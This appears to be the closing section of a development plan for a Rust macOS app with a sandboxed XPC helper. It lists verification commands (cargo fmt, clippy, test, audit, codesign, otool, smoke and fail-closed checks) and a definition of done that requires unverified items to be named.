- **Verification:** The discovery tests pass and both native test builds compile. The race fix is verified by reading the ordering, not by running the GUI.

---

## Verification Contract

| Check | Command or evidence | Applies to |
|---|---|---|
| Formatting | `cargo fmt --check --manifest-path rust/yopo/Cargo.toml` | all Rust units |
| Lint | `cargo clippy --locked --all-targets --manifest-path rust/yopo/Cargo.toml -- -D warnings` | all Rust units |
| Tests | `cargo test --locked --manifest-path rust/yopo/Cargo.toml` | U1, U2, U3, U5, U7, U10 |
| Signed build | `sh rust/yopo/build-local.sh` | U1, U3, U8 |
| Helper entitlements | `codesign -d --entitlements -` on the `.xpc` shows app-sandbox only | U1 |
| Helper linkage | `otool -L` on the helper lists neither AppKit nor libcurl | U1 |
| Bundle smoke | fixed samples piped to the bundled `yopo-rs --stdin --json`: codes 0, 11 and 2 | U3 |
| Fail closed | same samples with the service removed from a copy of the bundle: code 2 | U3 |
| Memory ceiling | `sh rust/yopo/tests/test-memory-ceiling.sh` | U4 |
| Native tests build | `sh rust/yopo/tests/build-window.sh` and `sh rust/yopo/tests/build-monitor.sh` compile | U1, U3 |
| Advisories | `cargo audit` and `cargo deny check` in `rust/yopo` | U9 |
| Shell syntax | `sh -n` on both build scripts | U8 |
| CI | first run of `rust.yml` on the pull request | U6, U9 |

Smoke checks never read the real clipboard and never open the window unattended. The native window and monitor test binaries are compiled but not run, because they drive the GUI. Fuzzing, notarization and the release workflow are reported as unverified unless CI or credentials prove them.

## Definition of Done

- Every requirement R1 to R15 is met or its gap is named in the PR body.
- All rows of the Verification Contract pass, or are reported as unverified with the reason.
- The signed bundle analyzes through the helper and fails closed without it.
- No abandoned experiment, debug hook reachable in release builds, or unused file remains in the diff.
- The pull request states that the bare release binary no longer analyzes, that the helper lives for the app session, and what isolation does not protect.
